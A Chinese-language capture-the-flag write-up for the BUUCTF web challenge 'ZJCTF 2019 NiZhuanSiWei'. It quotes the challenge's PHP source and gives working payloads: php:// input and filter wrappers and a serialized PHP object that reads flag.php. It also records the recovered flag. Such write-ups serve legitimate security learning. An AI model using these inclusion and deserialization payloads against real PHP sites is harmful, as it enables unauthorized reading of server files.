# [ZJCTF 2019] NiZhuanSiWei · 三段式：伪协议 → 源码 → 反序列化

- 日期：2026-11-12（连刷 20 题 · 第 11 题）
- 方向：Web / 文件包含 + 反序列化（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{710b81b8-1d2c-43f7-8590-92313d9f5186}`

## 信号

`highlight_file(__FILE__)` 给全源码：

```php
if(isset($text) && (file_get_contents($text,'r')==="welcome to the zjctf")){
    echo ... file_get_contents($text,'r') ...;
    if(preg_match("/flag/",$file)){ die("Not now!"); }
    else { include($file); $password = unserialize($password); echo $password; }
}
```

## 假设与排序

- **H1**：`text` 用 `php://input` 喂固定串 → 第一关；`file` 用 `php://filter` 读 `useless.php` 源码（不能带 `flag` 字样）→ 第二关；源码给出类，构造 `password` → 第三关。
- H2：`text=data://text/plain,welcome...` → 也可行，但 `php://input` 更稳（不依赖 allow_url_include）。
- H3：直接 `file=flag.php` → 被 `preg_match("/flag/")` 挡。

## 验证

读 `useless.php`：

```php
class Flag{ public $file;
  public function __tostring(){ if(isset($this->file)){ echo file_get_contents($this->file); }
    return ("U R SO CLOSE !///COME ON PLZ"); } }
```

`file=useless.php` + `password=O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}` → 输出 `oh u find it`。

`flag.php` 里 `if(2===3){ return ("CTF2{...}"); }` 是死分支，直接读看不到。改用 `php://filter/convert.base64-encode/resource=flag.php` 作 `$this->file`，base64 解出源码即得 flag。

## 突破口

三段各自都是"老套路"，难点在**串起来**：第一关的输入通道（`php://input`）和第三关的文件通道（`php://filter`）都是伪协议，但一个给 `file_get_contents` 用、一个给 `file_get_contents($this->file)` 用，作用点不同。

## 陷阱

- `echo file_get_contents(...)` 的输出里含 `<?php`，会被 HTML 当标签吃掉——现象是"只有 `oh u find it`"，很容易误判 flag 不在这个文件。用 base64 通道看原文。
- `preg_match("/flag/", $file)` 只查 `file` 参数，不查 `password` 里的序列化串——所以 `$this->file = "flag.php"` 是安全的。
